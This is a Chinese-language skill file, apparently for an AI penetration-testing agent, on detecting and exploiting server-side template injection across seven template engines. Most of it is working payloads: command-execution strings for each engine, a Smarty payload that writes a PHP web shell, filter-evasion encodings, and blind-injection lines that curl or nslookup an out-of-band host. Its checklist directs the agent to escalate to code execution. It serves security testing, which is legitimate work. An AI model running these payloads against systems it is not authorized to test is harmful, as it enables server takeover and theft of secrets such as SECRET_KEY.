---
name: web-ssti-deep
description: 确认模板注入（SSTI）时调用。含 7 种模板引擎的指纹判定、从探测到 RCE 的完整 payload 阶梯、以及被过滤后的绕过路径——SSTI 判定极易误报（回显 49 可能只是碰巧），本 skill 给的是可区分的验证法。
---

# SSTI 深挖（服务端模板注入）

**适用**：参数回显在页面/邮件/报告/PDF 里，且值可能被模板引擎渲染。

**核心难点**：`{{7*7}}` 返回 49 也可能是"用户输入被原样输出且页面里本来就有 49"。**必须做可区分测试**。

---

## 一、可区分测试（先解决误报）

```bash
# 用随机数，避免页面固有内容碰巧相同
A=$((RANDOM%900+100)); B=$((RANDOM%900+100)); R=$((A*B))
echo "期望结果: $R"

# 逐个引擎探测（同一参数）
curl -s "http://TARGET/?name={{${A}*${B}}}" | grep -o "$R"
curl -s "http://TARGET/?name=\${${A}*${B}}" | grep -o "$R"
curl -s "http://TARGET/?name=<%= ${A}*${B} %>" | grep -o "$R"
curl -s "http://TARGET/?name=#{${A}*${B}}" | grep -o "$R"
```

**判定**：响应里出现**那个随机乘积** → 该引擎确认。
只出现原始 payload 文本 → 未渲染。
两者都没有 → 可能被过滤，进第四节。

---

## 二、引擎指纹矩阵

| payload | Jinja2/Twig (Python/PHP) | Freemarker (Java) | Velocity (Java) | Smarty (PHP) | ERB (Ruby) | Thymeleaf (Java) | Handlebars (Node) |
|---|---|---|---|---|---|---|---|
| `{{7*7}}` | **49** | — | — | — | — | — | 49 |
| `{{7*'7'}}` | **7777777** | — | — | — | — | — | — |
| `${7*7}` | — | **49** | 49 | — | — | — | — |
| `#{7*7}` | — | — | — | — | — | **49** | — |
| `<%= 7*7 %>` | — | — | — | — | **49** | — | — |
| `{7*7}` | — | — | — | — | — | — | 49 |
| `%{7*7}` | — | — | — | — | — | — | — |

**关键区分**：`{{7*'7'}}` 在 Jinja2 返回 `7777777`（字符串重复），在 Twig 返回 `49`。这一步能定死是 Python 还是 PHP。

```bash
# 一次性跑完指纹矩阵
for p in "{{7*7}}" "{{7*'7'}}" "\${7*7}" "#{7*7}" "<%= 7*7 %>" "{7*7}"; do
  echo -n "[$p] -> "
  curl -s -G "http://TARGET/" --data-urlencode "name=$p" | grep -oE '\b(49|7777777)\b' | head -1
  echo
done
```

---

## 三、从探测到 RCE（按引擎）

### 3.1 Jinja2（Python，最常见）

```python
# 确认可执行
{{7*7}}                     → 49
{{config}}                  → 泄露 Flask 配置（含 SECRET_KEY）
{{self}}                    → 泄露模板对象

# 找可用类（标准路线）
{{''.__class__.__mro__[1].__subclasses__()}}
{{''.__class__.__mro__[1].__subclasses__()[INDEX]}}   # 找 subprocess.Popen 或 os._wrap_close

# 直接命令执行（任选其一）
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__["os"].popen("id").read() }}
{{ ''.__class__.__mro__[1].__subclasses__()[INDEX]('id',shell=True,stdout=-1).communicate()[0] }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}

# Flask SECRET_KEY 拿到后可伪造 session
{{config['SECRET_KEY']}}
```

**常用过滤绕过**：
```python
# 过滤了 _ 和 [ ] 和 .
{{ ''|attr('__class__')|attr('__mro__')|attr('__getitem__')(1)|attr('__subclasses__')() }}
# 用 request.args 传参避免关键字
{{ ''|attr(request.args.a)|attr(request.args.b)|attr(request.args.c)(1) }}
? a=__class__&b=__mro__&c=__getitem__
# 过滤了 os
{{ ''|attr('__cla'+'ss__') }}         拼接
{{ ''['\x5f\x5fclass\x5f\x5f'] }}     十六进制
# 用 |join 拼字符串
{{ ['__cla','ss__']|join }}
```

### 3.2 Twig（PHP）

```twig
{{7*7}}                    → 49
{{7*'7'}}                  → 49（区别于 Jinja2 的 7777777）
{{_self}}                  → 泄露模板名
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}   # Twig < 1.19
{{['id']|filter('system')}}                 # Twig 2.x/3.x
{{['id',0]|sort('system')}}
{{_self.env.enableDebug()}}{{_self.env.enableAutoReload()}}   # 配合其他
```

**注解**：Twig 2.x+ 官方已封堵大部分，需配合具体 CVE（如 CVE-2022-23614）。

### 3.3 Freemarker（Java）

```freemarker
${7*7}                     → 49
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}   # 经典 RCE
${"freemarker.template.utility.Execute"?new()("id")}
<#assign value="freemarker.template.utility.ObjectConstructor"?new()>${value("java.lang.ProcessBuilder","id").start()}
```

### 3.4 Velocity（Java）

```velocity
#set($e="e")
$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")
```

### 3.5 Smarty（PHP）

```smarty
{7*7}                      → 49
{php}echo `id`;{/php}                          # Smarty 2.x
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']); ?>",self::clearConfig())}   # Smarty 3.x
{system("id")}                                  # 部分配置
```

### 3.6 ERB（Ruby）

```erb
<%= 7*7 %>                 → 49
<%= system("id") %>
<%= `id` %>
<%= IO.popen("id").read %>
```

### 3.7 Thymeleaf（Java / Spring）

```
#{7*7} → 49
${T(java.lang.Runtime).getRuntime().exec('id')}
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x     # 预处理变体
```
**注意**：Thymeleaf 必须是**视图层渲染用户输入**才行（Spring 的 `@RequestParam` 直接拼进模板名 = 高危）。

### 3.8 Handlebars（Node）

```handlebars
{{7*7}}                    → 49
{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}
...（复杂原型链，详见 CVE-2021-23369）
{{/with}}{{/with}}{{/with}}
```

---

## 四、被过滤时的绕过阶梯

### 第 1 级 — 关键字编码
```
{{7*7}}          被拦  →  {{ 7 * 7 }}        加空格
{{7*7}}          被拦  →  {{7*7}}             URL 编码 %7B%7B7*7%7D%7D
__class__        被拦  →  __cla''ss__        字符串拼接
_                被拦  →  \x5f               十六进制（Jinja2 支持 \x 转义）
.                被拦  →  ['__class__']      用中括号
              被拦  →  |attr('__class__')   用 attr 过滤器
[ ]              被拦  →  __getitem__(0)     方法调用
```

### 第 2 级 — 换注入位置
```
URL 参数      →  表单字段
表单字段      →  JSON body
JSON body     →  Header（User-Agent、X-Forwarded-For 若被渲染进邮件/日志页面）
              →  文件名（生成 PDF/缩略图时）
              →  Cookie（若被模板渲染）
```

### 第 3 级 — 盲 SSTI（无回显）
```
用带外验证：
{{ ''.__class__.__mro__[1].__subclasses__()[INDEX]('curl http://UNIQUE.oast.pro/x',shell=True) }}
或用 DNS：
{{ cycler.__init__.__globals__.os.popen('nslookup UNIQUE.oast.pro').read() }}
```
判定：interactsh / 自控 DNS 收到请求 → 确认存在且可执行。

---

## 五、容易漏的 SSTI 入口

```
1. 邮件模板（改名字 → 邮件里渲染）— 常盲打，需 OOB
2. PDF / 报告生成（发票、导出）
3. 前端模板（Angular/Vue 的 {{}} 客户端注入 = 客户端 SSTI，能 XSS）
4. 错误页面（把用户输入拼进错误消息模板）
5. 国际化 / 语言文件（Lang 参数）
6. 文件名 / 备注 / 备注字段 被渲染到后台管理界面
```

**客户端 SSTI 判定**（Angular/Vue）：
```
{{7*7}} 在浏览器里变成 49 → 客户端模板注入 → 可 XSS
配合沙箱逃逸：{{constructor.constructor('alert(1)')()}}
```

---

## 六、取证与写回

```
vulnclass = "ssti"

severity:
  critical → 拿到命令执行（RCE）
  high     → 能读配置/环境变量（SECRET_KEY、DB 密码）
  medium   → 能执行简单表达式（7*7=49）但未找到 RCE 路径
  low      → 能渲染但无法执行代码
```

**证据要求**：
```
确认表达式：traffic_refs = [{role:"baseline", note:"name=test 原样回显"},
                            {role:"proof",    note:"name={{A*B}} 返回乘积 R，非原样 payload"}]
RCE：追加 {role:"verification", note:"payload 返回 uid=0(root) ..."}
盲 SSTI：evidence 里贴 OOB 命中日志
```

**排除时**（重要，SSTI 误报率高）：
```
record_fact(
  summary="<参数> 未发现模板注入",
  detail="用随机乘积($A*$B=$R)探测 6 种引擎语法({{}}/ ${}/ #{}/ <%= %>/ {})，均返回原样 payload 文本或空；未出现计算结果；另试了 URL 编码与空格变形",
  confidence="observed"   ← 随机乘积测试是确定性证据
)
```

---

## 七、完成定义

- [ ] 已用**随机乘积**而非 7*7 探测（避免误报）
- [ ] 已跑完 6~7 种引擎指纹矩阵
- [ ] 命中引擎后：已尝试该引擎的 RCE payload 至少 3 种
- [ ] 有过滤时：绕过阶梯第 1–2 级走完
- [ ] 无回显时：盲 SSTI + OOB 已验证
- [ ] 已检查易漏入口（邮件/PDF/文件名/错误页/客户端）
- [ ] 确认 → `report_finding` 带 baseline + proof（RCE 再加 verification）
- [ ] 排除 → `record_fact` 注明用了随机乘积测试
